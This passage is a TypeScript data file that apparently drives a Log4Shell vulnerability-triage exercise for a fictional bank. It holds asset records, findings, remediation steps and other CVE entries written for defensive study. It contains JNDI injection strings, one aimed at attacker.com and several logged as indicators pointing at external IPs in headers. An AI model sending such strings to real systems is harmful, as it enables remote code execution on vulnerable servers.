import type { Task, Finding, Asset, ChatMessage, CopilotMessage, SkillEntry, SiemEvent } from './types'

// ─── TASK ──────────────────────────────────────────────────────────────────

export const TASK: Task = {
  id: 'SEC-5012',
  title: 'Triage Log4Shell findings',
  priority: 'P1',
  dueTime: '2:00 PM',
  assetsReviewed: 3,
  totalAssets: 7,
}

// ─── ASSETS ────────────────────────────────────────────────────────────────

export const ASSETS: Asset[] = [
  {
    id: 'core-banking-txn-svc',
    name: 'core-banking-txn-svc',
    type: 'Microservice / API',
    ownerTeam: 'Core Banking Engineering',
    ownerLead: 'Marcus Webb',
    networkSegment: 'prod-core / 10.0.1.0/24',
    dataClassification: 'Confidential — Financial Transaction Data',
    internetFacing: true,
    outboundInternet: true,
    businessCriticalityTier: 1,
    businessFunction:
      'The core banking transaction service is the central processing engine for all financial transactions at Meridian Financial. It handles real-time ACH transfers, wire transactions, check clearing, and internal fund movements — approximately 2.3 million transactions per day, peaking at 18,000 per minute during business hours. It maintains direct integrations with the Federal Reserve payment network, SWIFT, and Meridian\'s internal ledger systems. Any compromise would immediately disrupt transaction processing, trigger mandatory FFIEC regulatory reporting obligations, and create direct financial liability. Classified as Tier 1 under Meridian\'s Business Continuity Plan, with a Recovery Time Objective of 4 hours and Recovery Point Objective of 15 minutes.',
    softwareInventory: [
      { name: 'Apache Log4j', version: '2.14.1', vendor: 'Apache Software Foundation' },
      { name: 'Java OpenJDK', version: '11.0.13', vendor: 'Eclipse Adoptium' },
      { name: 'Spring Boot', version: '2.6.2', vendor: 'VMware' },
      { name: 'PostgreSQL JDBC', version: '42.3.1', vendor: 'PostgreSQL Global Development Group' },
    ],
    changeHistory: [
      {
        date: '2026-04-12 06:14',
        author: 'VulnBot',
        change:
          'CVE-2021-44228 (Log4Shell) flagged by automated scanner. SIEM correlation: 12 active exploitation attempts detected in 23:48–06:14 window. Ticket SEC-5012 created. P1.',
        type: 'security',
        highlight: true,
      },
      {
        date: '2026-03-18',
        author: 'Ops / P. Nguyen',
        change: 'Routine deployment: v3.14.2 → v3.14.5. No Log4j version change.',
        type: 'deploy',
      },
      {
        date: '2026-02-01',
        author: 'Security / K. Walsh',
        change:
          'Annual penetration test completed. No critical findings. Log4j version noted for future remediation planning.',
        type: 'security',
      },
      {
        date: '2025-11-10',
        author: 'Core Banking Eng',
        change:
          'Spring Boot upgraded 2.5.x → 2.6.2. Log4j remains at 2.14.1 (transitive dependency of spring-boot-starter-logging).',
        type: 'patch',
      },
    ],
  },
  {
    id: 'customer-portal-web',
    name: 'customer-portal-web',
    type: 'Web Application',
    ownerTeam: 'Digital Banking',
    ownerLead: 'Aisha Okonkwo',
    networkSegment: 'prod-dmz / 203.0.113.0/28',
    dataClassification: 'Confidential — Customer PII',
    internetFacing: true,
    outboundInternet: true,
    businessCriticalityTier: 1,
    businessFunction:
      "Meridian's primary digital banking interface, serving over 400,000 active customers. Provides account management, bill pay, funds transfer, statement access, and customer service functions. The system holds authenticated sessions, full PII (name, address, SSN last-4, account numbers), and behavioral analytics data. Subject to GLBA, PCI-DSS, and state-level data breach notification laws in all 50 states. A compromise resulting in data exfiltration would trigger mandatory notification to all affected customers, potential FTC regulatory action, and significant reputational damage at a time when Meridian is competing with digital-native fintech entrants.",
    softwareInventory: [
      { name: 'Apache Log4j', version: '2.14.1', vendor: 'Apache Software Foundation' },
      { name: 'Java OpenJDK', version: '11.0.13', vendor: 'Eclipse Adoptium' },
      { name: 'React', version: '18.2.0', vendor: 'Meta' },
      { name: 'Nginx', version: '1.22.1', vendor: 'NGINX Inc.' },
    ],
    changeHistory: [
      {
        date: '2026-04-12 06:14',
        author: 'VulnBot',
        change:
          'CVE-2021-44228 (Log4Shell) flagged by automated scanner. Internet-facing, JNDI enabled, no mitigations detected. Ticket SEC-5012.',
        type: 'security',
        highlight: true,
      },
      {
        date: '2026-04-08',
        author: 'Digital Banking / T. Park',
        change: 'UI refresh: updated account summary dashboard components. No backend changes.',
        type: 'deploy',
      },
      {
        date: '2026-01-22',
        author: 'Security',
        change:
          'WAF rules updated. Log4Shell signature added to Cloudflare WAF (partial surface-level mitigation only — does not address server-side JNDI execution).',
        type: 'security',
      },
      {
        date: '2025-09-15',
        author: 'Platform Eng',
        change: 'Infrastructure migration to AWS EKS. Log4j version unchanged at 2.14.1.',
        type: 'config',
      },
    ],
  },
  {
    id: 'internal-wiki-confluence',
    name: 'internal-wiki-confluence',
    type: 'Internal Web Application',
    ownerTeam: 'IT Operations',
    ownerLead: 'James Reilly',
    networkSegment: 'corp-internal / 10.10.5.0/24',
    dataClassification: 'Internal — Operational Documentation',
    internetFacing: false,
    outboundInternet: true,
    businessCriticalityTier: 3,
    businessFunction:
      "Meridian's internal knowledge management platform, running Atlassian Confluence 7.13. Contains internal runbooks, architecture diagrams, incident post-mortems, HR policy documents, and departmental wikis. Accessible only within the corporate network via VPN. While content is operationally sensitive, it is not directly connected to financial transaction systems or customer data stores. A compromise could expose internal operational details useful for lateral movement, but does not directly impact customer-facing services or financial operations.",
    softwareInventory: [
      { name: 'Atlassian Confluence', version: '7.13.7', vendor: 'Atlassian' },
      { name: 'Apache Log4j', version: '2.14.1', vendor: 'Apache Software Foundation' },
      { name: 'Java OpenJDK', version: '11.0.10', vendor: 'Eclipse Adoptium' },
      { name: 'PostgreSQL', version: '13.4', vendor: 'PostgreSQL Global Development Group' },
    ],
    changeHistory: [
      {
        date: '2026-04-12 06:14',
        author: 'VulnBot',
        change:
          'CVE-2021-44228 (Log4Shell) flagged by automated scanner. Internal only — not internet-reachable. JNDI enabled.',
        type: 'security',
      },
      {
        date: '2025-12-03',
        author: 'IT Ops / J. Reilly',
        change: 'Confluence upgraded 7.13.4 → 7.13.7. Log4j version unchanged at 2.14.1.',
        type: 'patch',
      },
      {
        date: '2025-07-11',
        author: 'Network Ops',
        change:
          'Moved from public DMZ to corp-internal segment. No longer internet-reachable. VPN required for access.',
        type: 'network',
      },
    ],
  },
  {
    id: 'marketing-microsite',
    name: 'marketing-microsite',
    type: 'Web Application',
    ownerTeam: 'Marketing / Digital',
    ownerLead: 'Sofia Carvalho',
    networkSegment: 'prod-dmz / 203.0.113.64/28',
    dataClassification: 'Public',
    internetFacing: true,
    outboundInternet: true,
    businessCriticalityTier: 4,
    businessFunction:
      "A static-content marketing site promoting Meridian's personal banking products, interest rates, and promotional campaigns. Hosted on a CDN-backed web tier, fully separate from core banking infrastructure. Contains no customer data, no authentication system, and no connections to internal systems. Traffic is inbound-only — the site displays information but does not process transactions or accept sensitive input. Managed by the Marketing team via a headless CMS. Its compromise would result in reputational damage (defacement) or potential use as a malware distribution point, but carries no direct financial, data privacy, or regulatory consequence.",
    softwareInventory: [
      { name: 'Apache Log4j', version: '2.14.1', vendor: 'Apache Software Foundation' },
      { name: 'Java OpenJDK', version: '11.0.13', vendor: 'Eclipse Adoptium' },
      { name: 'Node.js', version: '18.12.0', vendor: 'OpenJS Foundation' },
      { name: 'Contentful CMS SDK', version: '10.3.0', vendor: 'Contentful' },
    ],
    changeHistory: [
      {
        date: '2026-04-12 06:14',
        author: 'VulnBot',
        change:
          'CVE-2021-44228 (Log4Shell) flagged by automated scanner (version-based detection). Note: JNDI mitigation was applied on 2026-03-05. Scanner does not check config — this flag is expected.',
        type: 'security',
      },
      {
        date: '2026-03-05',
        author: 'AppSec / K. Walsh',
        change:
          'SECURITY HARDENING: JNDI lookup disabled via JVM flag -Dlog4j2.formatMsgNoLookups=true. Deployed to production. Change ticket: CHG-3847. Breaks exploit chain for CVE-2021-44228. Scanner will continue to flag by version — this is expected behavior.',
        type: 'security',
        highlight: true,
      },
      {
        date: '2026-02-10',
        author: 'Marketing / S. Carvalho',
        change: 'Q1 campaign launch: updated rate tables, new product photography, promotional banner.',
        type: 'deploy',
      },
      {
        date: '2025-11-20',
        author: 'Platform Eng',
        change: 'Migrated to Cloudflare CDN. Log4j version remains 2.14.1.',
        type: 'config',
      },
      {
        date: '2025-09-08',
        author: 'Platform Eng',
        change:
          'Log4j 2.14.1 introduced as logging dependency via marketing analytics package upgrade.',
        type: 'deploy',
      },
    ],
  },
  {
    id: 'legacy-reporting-server',
    name: 'legacy-reporting-server',
    type: 'Reporting Server',
    ownerTeam: 'Finance / Regulatory Reporting',
    ownerLead: 'David Kim',
    networkSegment: 'fin-reporting-isolated / 172.16.100.0/24',
    dataClassification: 'Confidential — Financial Reporting Data',
    internetFacing: false,
    outboundInternet: false,
    businessCriticalityTier: 3,
    businessFunction:
      "A legacy financial reporting server running IBM Cognos Analytics 11, used to generate regulatory compliance reports (FFIEC Call Report, CRA filings) and internal management reports. The server sits on an isolated financial reporting network segment established in 2019 to meet audit isolation requirements. It has no outbound internet connectivity and communicates only with read-only replicas of the core banking data warehouse via a dedicated private network. Scheduled for decommission in Q3 2026 when Meridian completes migration to a cloud-based reporting platform.",
    softwareInventory: [
      { name: 'IBM Cognos Analytics', version: '11.1.7', vendor: 'IBM' },
      { name: 'Apache Log4j', version: '2.14.1', vendor: 'Apache Software Foundation' },
      { name: 'Java OpenJDK', version: '8u312', vendor: 'Eclipse Adoptium' },
      { name: 'Windows Server', version: '2016', vendor: 'Microsoft' },
    ],
    changeHistory: [
      {
        date: '2026-04-12 06:14',
        author: 'VulnBot',
        change:
          'CVE-2021-44228 (Log4Shell) flagged by automated scanner. Note: host has no outbound internet access — JNDI callback to attacker infrastructure cannot complete. See 2019 network segmentation record.',
        type: 'security',
      },
      {
        date: '2026-03-01',
        author: 'IT Ops',
        change:
          'Quarterly patch cycle: OS and Cognos security patches applied. Log4j version unchanged at 2.14.1 (locked by Cognos Analytics 11 dependency).',
        type: 'patch',
      },
      {
        date: '2023-06-15',
        author: 'Finance Eng',
        change:
          'Cognos Analytics upgraded 10.2 → 11.1. Log4j 2.14.1 introduced as transitive dependency.',
        type: 'deploy',
      },
      {
        date: '2019-06-14',
        author: 'Network Ops / CISO approval',
        change:
          'NETWORK ISOLATION: Server relocated to isolated financial reporting segment (172.16.100.0/24). All outbound internet access disabled per audit isolation requirement REQ-2019-104. Permitted connections: read-only access to data warehouse replica only (10.0.50.100:5432). Firewall rule set FW-FINRPT applied. Change ticket: CHG-1204. CISO sign-off: D. Hartmann.',
        type: 'network',
        highlight: true,
      },
    ],
  },
  {
    id: 'payroll-system',
    name: 'payroll-system',
    type: 'Enterprise Application',
    ownerTeam: 'HR Operations',
    ownerLead: 'Nicole Torres',
    networkSegment: 'corp-internal / 10.10.8.0/24',
    dataClassification: 'Confidential — Employee PII / Compensation Data',
    internetFacing: false,
    outboundInternet: true,
    businessCriticalityTier: 2,
    businessFunction:
      "Meridian's payroll processing system, running Workday Payroll. Processes bi-weekly payroll for all 1,847 Meridian employees, including salary, bonus, and benefits data. Holds full employee PII: SSNs, bank account numbers for direct deposit, compensation history, and tax withholding records. Accessible only from within the corporate network, managed by HR Operations. A compromise would expose employee compensation data, enable fraudulent payroll modifications, and trigger data breach notification obligations under applicable state laws.",
    softwareInventory: [
      { name: 'Workday Payroll', version: '2023.2', vendor: 'Workday' },
      { name: 'Apache Log4j', version: '2.14.1', vendor: 'Apache Software Foundation' },
      { name: 'Java OpenJDK', version: '11.0.13', vendor: 'Eclipse Adoptium' },
      { name: 'Oracle Database', version: '19c', vendor: 'Oracle' },
    ],
    changeHistory: [
      {
        date: '2026-04-12 06:14',
        author: 'VulnBot',
        change:
          'CVE-2021-44228 (Log4Shell) flagged by automated scanner. Internal only. JNDI enabled. No mitigations detected.',
        type: 'security',
      },
      {
        date: '2026-02-28',
        author: 'HR Ops / N. Torres',
        change: 'Q1 compensation cycle: merit increase data loaded. No software changes.',
        type: 'config',
      },
      {
        date: '2025-11-15',
        author: 'Workday Support',
        change:
          'Workday Payroll updated to 2023.2. Log4j version unchanged (Workday-managed dependency).',
        type: 'patch',
      },
    ],
  },
  {
    id: 'dev-test-sandbox-01',
    name: 'dev-test-sandbox-01',
    type: 'Development Environment',
    ownerTeam: 'AppSec / Engineering',
    ownerLead: "Ryan O'Brien",
    networkSegment: 'dev-isolated / 192.168.50.0/24',
    dataClassification: 'Non-sensitive — Synthetic Test Data Only',
    internetFacing: false,
    outboundInternet: false,
    businessCriticalityTier: 4,
    businessFunction:
      "A development and testing sandbox used by the AppSec and engineering teams for security testing, integration testing, and tooling development. Contains only synthetically generated test data — no real customer records, employee information, or financial data. The environment is provisioned from a base image and completely rebuilt on the first Monday of each month to maintain a known-good state. It runs the same software stack as production to enable realistic testing, but is isolated from all production data sources and financial networks. Its compromise would have no direct business impact, though it could provide an attacker with knowledge of Meridian's technology stack.",
    softwareInventory: [
      { name: 'Apache Log4j', version: '2.14.1', vendor: 'Apache Software Foundation' },
      { name: 'Java OpenJDK', version: '11.0.13', vendor: 'Eclipse Adoptium' },
      { name: 'Docker', version: '24.0.5', vendor: 'Docker Inc.' },
      { name: 'Kubernetes', version: '1.27.4', vendor: 'CNCF' },
    ],
    changeHistory: [
      {
        date: '2026-04-12 06:14',
        author: 'VulnBot',
        change: 'CVE-2021-44228 (Log4Shell) flagged by automated scanner.',
        type: 'security',
      },
      {
        date: '2026-04-07',
        author: 'AutoProvisioner',
        change: 'Monthly rebuild complete. Environment reset to base image v2026.04. All data wiped.',
        type: 'deploy',
      },
      {
        date: '2026-03-03',
        author: 'AutoProvisioner',
        change: 'Monthly rebuild complete. Environment reset to base image v2026.03.',
        type: 'deploy',
      },
    ],
  },
]

export function getAsset(id: string): Asset | undefined {
  return ASSETS.find((a) => a.id === id)
}

// ─── FINDINGS ──────────────────────────────────────────────────────────────

const LOG4SHELL_DESCRIPTION = `Apache Log4j2 versions 2.0-beta9 through 2.14.1 contain a critical remote code execution vulnerability in the JNDI (Java Naming and Directory Interface) lookup mechanism. When a vulnerable application logs a user-controlled string containing a specially crafted JNDI URI — for example \${jndi:ldap://attacker.com/exploit} — Log4j initiates an outbound network connection to the specified server and retrieves a remote Java class, which is then executed by the JVM.

The exploit chain requires: (1) the application uses a vulnerable Log4j version, (2) user-controlled input flows into the logger, (3) the JVM can make outbound JNDI/LDAP connections to attacker infrastructure. Breaking any step in this chain prevents exploitation. In particular, setting the JVM flag -Dlog4j2.formatMsgNoLookups=true prevents Log4j from processing JNDI expressions in log messages, breaking step 2–3 of the chain.

The vulnerability was disclosed on December 9, 2021, and saw mass exploitation within hours. It is one of the most widely exploited vulnerabilities in internet history. Proof-of-concept code is publicly available, and active exploit kits are in circulation.`

const LOG4SHELL_AFFECTED =
  'Apache Log4j 2.0-beta9 through 2.14.1 (safe versions: 2.17.1+ for Java 8, 2.12.4+ for Java 7, 2.3.2+ for Java 6)'

const LOG4SHELL_REMEDIATION = [
  'Upgrade to Apache Log4j 2.17.1 (Java 8), 2.12.4 (Java 7), or 2.3.2 (Java 6) — preferred full remediation',
  'If immediate upgrade is not possible: set JVM flag -Dlog4j2.formatMsgNoLookups=true — breaks JNDI exploit chain',
  'If JVM flag cannot be set: remove the JndiLookup class from the classpath (zip -q -d log4j-core-*.jar org/apache/logging/log4j/core/lookup/JndiLookup.class)',
  'Apply WAF rules to detect and block ${jndi:...} patterns in incoming request parameters, headers, and body',
]

export const LOG4J_FINDINGS: Finding[] = [
  {
    id: 'finding-core-banking',
    cveId: 'CVE-2021-44228',
    name: 'Apache Log4j2 JNDI RCE (Log4Shell)',
    assetId: 'core-banking-txn-svc',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'Critical',
    exposure: 'Internet-Facing',
    exploitAvailable: true,
    jndiEnabled: true,
    firstDetected: '2026-04-12 06:14',
    mitigationsDetected: null,
    threatIntel: {
      attempts: 12,
      timeframe: 'Last 6 hours (23:48 – 06:14)',
      sources: [
        '45.142.212.100 (TOR exit node — ThreatConnect: High confidence)',
        '185.220.101.45 (known scanner infra — Shodan flagged)',
        '194.165.16.29 (prior C2 indicator — MISP feed)',
        '91.92.251.103 (repeat offender — 4 prior attempts)',
      ],
      lastSeen: '2026-04-12 06:09',
      indicators: [
        '${jndi:ldap://45.142.212.100:1389/exploit}',
        '${jndi:rmi://185.220.101.45/j}',
        'User-Agent: Mozilla/5.0 ${jndi:ldap://45.142.212.100/ua}',
        'X-Api-Version: ${jndi:dns://194.165.16.29/a}',
      ],
    },
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description: LOG4SHELL_DESCRIPTION,
    affectedVersions: LOG4SHELL_AFFECTED,
    remediationOptions: LOG4SHELL_REMEDIATION,
  },
  {
    id: 'finding-customer-portal',
    cveId: 'CVE-2021-44228',
    name: 'Apache Log4j2 JNDI RCE (Log4Shell)',
    assetId: 'customer-portal-web',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'Critical',
    exposure: 'Internet-Facing',
    exploitAvailable: true,
    jndiEnabled: true,
    firstDetected: '2026-04-12 06:14',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description: LOG4SHELL_DESCRIPTION,
    affectedVersions: LOG4SHELL_AFFECTED,
    remediationOptions: LOG4SHELL_REMEDIATION,
  },
  {
    id: 'finding-internal-wiki',
    cveId: 'CVE-2021-44228',
    name: 'Apache Log4j2 JNDI RCE (Log4Shell)',
    assetId: 'internal-wiki-confluence',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'High',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: true,
    firstDetected: '2026-04-12 06:14',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description: LOG4SHELL_DESCRIPTION,
    affectedVersions: LOG4SHELL_AFFECTED,
    remediationOptions: LOG4SHELL_REMEDIATION,
  },
  {
    id: 'finding-marketing-microsite',
    cveId: 'CVE-2021-44228',
    name: 'Apache Log4j2 JNDI RCE (Log4Shell)',
    assetId: 'marketing-microsite',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'Low',
    exposure: 'Internet-Facing',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-12 06:14',
    mitigationsDetected:
      'JNDI lookup disabled via JVM flag -Dlog4j2.formatMsgNoLookups=true (applied 2026-03-05, change ticket CHG-3847). Scanner detection is version-based only — this mitigation breaks the JNDI exploit chain. Log4j version remains 2.14.1 pending full upgrade.',
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description: LOG4SHELL_DESCRIPTION,
    affectedVersions: LOG4SHELL_AFFECTED,
    remediationOptions: LOG4SHELL_REMEDIATION,
  },
  {
    id: 'finding-legacy-reporting',
    cveId: 'CVE-2021-44228',
    name: 'Apache Log4j2 JNDI RCE (Log4Shell)',
    assetId: 'legacy-reporting-server',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'Low',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: true,
    firstDetected: '2026-04-12 06:14',
    mitigationsDetected:
      'Network isolation: host has no outbound internet access (fin-reporting-isolated segment, firewall rule FW-FINRPT, in place since 2019). Log4Shell requires the target to reach attacker-controlled JNDI infrastructure — this host cannot initiate outbound connections.',
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description: LOG4SHELL_DESCRIPTION,
    affectedVersions: LOG4SHELL_AFFECTED,
    remediationOptions: LOG4SHELL_REMEDIATION,
  },
  {
    id: 'finding-payroll',
    cveId: 'CVE-2021-44228',
    name: 'Apache Log4j2 JNDI RCE (Log4Shell)',
    assetId: 'payroll-system',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'High',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: true,
    firstDetected: '2026-04-12 06:14',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description: LOG4SHELL_DESCRIPTION,
    affectedVersions: LOG4SHELL_AFFECTED,
    remediationOptions: LOG4SHELL_REMEDIATION,
  },
  {
    id: 'finding-dev-sandbox',
    cveId: 'CVE-2021-44228',
    name: 'Apache Log4j2 JNDI RCE (Log4Shell)',
    assetId: 'dev-test-sandbox-01',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'Low',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: true,
    firstDetected: '2026-04-12 06:14',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description: LOG4SHELL_DESCRIPTION,
    affectedVersions: LOG4SHELL_AFFECTED,
    remediationOptions: LOG4SHELL_REMEDIATION,
  },
]

export const NOISE_FINDINGS: Finding[] = [
  {
    id: 'noise-cve-2024-3400',
    cveId: 'CVE-2024-3400',
    name: 'Palo Alto PAN-OS GlobalProtect OS Command Injection',
    assetId: 'meridian-fw-edge-01',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'Critical',
    exposure: 'Internet-Facing',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-10 09:22',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description:
      'A command injection vulnerability in the GlobalProtect feature of Palo Alto Networks PAN-OS software allows an unauthenticated attacker to execute arbitrary code with root privileges on the firewall. The vulnerability is in the telemetry feature of GlobalProtect gateways. Actively exploited in the wild by UTA0218 threat group (Volexity attribution). Exploitation is trivially simple via a crafted HTTP request.',
    affectedVersions:
      'PAN-OS 10.2 < 10.2.9-h1, PAN-OS 11.0 < 11.0.4-h1, PAN-OS 11.1 < 11.1.2-h3',
    remediationOptions: [
      'Upgrade to PAN-OS 10.2.9-h1, 11.0.4-h1, or 11.1.2-h3 or later',
      'Disable device telemetry as a temporary mitigation if upgrade is not immediately possible',
    ],
  },
  {
    id: 'noise-cve-2023-46604',
    cveId: 'CVE-2023-46604',
    name: 'Apache ActiveMQ ClassInfo OpenWire RCE',
    assetId: 'messaging-broker-prod',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'Critical',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-09 14:37',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description:
      "The Java OpenWire protocol marshaller in Apache ActiveMQ is vulnerable to remote code execution. Sending a specially crafted ClassInfo OpenWire command to the broker exploits a deserialization flaw, allowing an attacker to run arbitrary shell commands. Exploited by ransomware groups including HelloKitty and TellYouThePass within days of disclosure.",
    affectedVersions:
      'Apache ActiveMQ < 5.15.16, < 5.16.7, < 5.17.6, < 5.18.3',
    remediationOptions: [
      'Upgrade to Apache ActiveMQ 5.15.16, 5.16.7, 5.17.6, or 5.18.3',
      'Restrict network access to port 61616 (OpenWire) to trusted hosts only',
    ],
  },
  {
    id: 'noise-cve-2024-21413',
    cveId: 'CVE-2024-21413',
    name: 'Microsoft Outlook MonikerLink Remote Code Execution',
    assetId: 'exchange-server-01',
    scannerSeverity: 'Critical',
    scannerScore: 9.8,
    trueRisk: 'Critical',
    exposure: 'Internet-Facing',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-11 08:15',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
    description:
      "A critical RCE vulnerability in Microsoft Outlook when processing specially crafted MonikerLinks. An attacker can craft a malicious hyperlink that bypasses Outlook's Protected View security feature and executes arbitrary code without requiring user interaction beyond opening the email. The vulnerability also leaks NTLM credential hashes to attacker infrastructure.",
    affectedVersions:
      'Microsoft Office 2016, 2019, LTSC 2021, Microsoft 365 Apps — pre-February 2024 security updates',
    remediationOptions: [
      'Apply Microsoft February 2024 security updates (KB5002543, KB5002537)',
      'Enable Protected View for all email attachments',
      'Block outbound SMB (port 445) to prevent NTLM relay attacks',
    ],
  },
  {
    id: 'noise-cve-2024-6387',
    cveId: 'CVE-2024-6387',
    name: 'OpenSSH regreSSHion Signal Handler Race Condition RCE',
    assetId: 'bastion-host-01',
    scannerSeverity: 'High',
    scannerScore: 8.1,
    trueRisk: 'High',
    exposure: 'Internet-Facing',
    exploitAvailable: false,
    jndiEnabled: false,
    firstDetected: '2026-04-08 11:42',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H',
    description:
      "A regression of CVE-2006-5051 in OpenSSH's server (sshd). A signal handler race condition allows unauthenticated remote code execution as root on glibc-based Linux systems. Exploitation requires the connection to be held open for 60–120 seconds (within the LoginGraceTime window). Currently complex in practice but proof-of-concept code is available and active scanning is ongoing.",
    affectedVersions: 'OpenSSH 8.5p1 through 9.7p1 on glibc-based Linux systems',
    remediationOptions: [
      'Upgrade to OpenSSH 9.8p1 or later',
      'Set LoginGraceTime=0 in sshd_config as a short-term workaround',
      'Restrict SSH access by source IP with AllowUsers and firewall rules',
    ],
  },
  {
    id: 'noise-cve-2023-22515',
    cveId: 'CVE-2023-22515',
    name: 'Atlassian Confluence Broken Access Control — Admin Account Creation',
    assetId: 'internal-wiki-confluence',
    scannerSeverity: 'Critical',
    scannerScore: 10.0,
    trueRisk: 'High',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-07 16:55',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description:
      "Atlassian Confluence Data Center and Server allow unauthorized users to create Confluence administrator accounts via specific network endpoints (the /setup/* path). This allows an attacker who can reach the Confluence service to gain full admin control without prior credentials. Actively exploited by multiple threat actor groups within days of disclosure.",
    affectedVersions: 'Confluence Data Center and Server 8.0.0 through 8.3.2',
    remediationOptions: [
      'Upgrade to Confluence 8.3.3, 8.4.3, or 8.5.2',
      'Block external access to /setup/* endpoints at the network perimeter',
    ],
  },
  {
    id: 'noise-cve-2024-1709',
    cveId: 'CVE-2024-1709',
    name: 'ConnectWise ScreenConnect Authentication Bypass',
    assetId: 'it-remote-mgmt-01',
    scannerSeverity: 'High',
    scannerScore: 10.0,
    trueRisk: 'High',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-06 09:11',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H',
    description:
      'An authentication bypass in ConnectWise ScreenConnect allows an unauthenticated attacker to execute code or directly access confidential data. The bypass is trivially exploitable and allows creation of a new admin account or hijacking of existing remote sessions. Widely exploited within 48 hours of disclosure, including by LockBit affiliates.',
    affectedVersions: 'ScreenConnect < 23.9.8',
    remediationOptions: [
      'Upgrade to ScreenConnect 23.9.8 immediately',
      'Take the ScreenConnect server offline until patched if upgrade cannot be applied within 4 hours',
    ],
  },
  {
    id: 'noise-cve-2023-4966',
    cveId: 'CVE-2023-4966',
    name: 'Citrix NetScaler ADC/Gateway Session Token Disclosure (Citrix Bleed)',
    assetId: 'citrix-adc-prod',
    scannerSeverity: 'High',
    scannerScore: 9.4,
    trueRisk: 'High',
    exposure: 'Internet-Facing',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-05 17:03',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:H',
    description:
      "A sensitive information disclosure in NetScaler ADC and NetScaler Gateway allows an unauthenticated remote attacker to read memory contents from the appliance, disclosing valid session tokens. Stolen tokens can be replayed to bypass authentication and hijack active sessions without credentials. Exploited by LockBit and other ransomware groups to maintain persistent access.",
    affectedVersions: 'NetScaler ADC and Gateway pre-October 2023 security patches',
    remediationOptions: [
      'Apply NetScaler security update (October 2023)',
      'Kill all active sessions after patching to invalidate any stolen tokens',
      'Monitor for anomalous session activity from unusual source IPs or geographies',
    ],
  },
  {
    id: 'noise-cve-2024-27198',
    cveId: 'CVE-2024-27198',
    name: 'JetBrains TeamCity On-Premises Authentication Bypass',
    assetId: 'devops-teamcity-01',
    scannerSeverity: 'High',
    scannerScore: 9.8,
    trueRisk: 'High',
    exposure: 'Internal',
    exploitAvailable: true,
    jndiEnabled: false,
    firstDetected: '2026-04-04 10:28',
    mitigationsDetected: null,
    threatIntel: null,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
    description:
      'An authentication bypass in JetBrains TeamCity On-Premises allows an unauthenticated attacker to perform administrative actions, including creating a new admin user or obtaining an admin authentication token. Exploited by Russian SVR-linked groups (Midnight Blizzard / Cozy Bear) to compromise CI/CD infrastructure and inject malicious build steps.',
    affectedVersions: 'TeamCity On-Premises < 2023.11.4',
    remediationOptions: [
      'Upgrade to TeamCity 2023.11.4 or later',
      'Restrict TeamCity to internal networks only — not exposed to internet',
      'Audit admin account list and API token inventory after patching',
    ],
  },
  {
    id: 'noise-cve-2023-20198',
    cveId: 'CVE-2023-20198',
    name: 'Cisco IOS XE Web UI Privilege Escalation',
    assetId: 'core-switch-mgmt',
    scannerSeverity: 'High',
    scannerScore: 10.0,
    trueRisk: 'High',
    exposure: 'Internal',
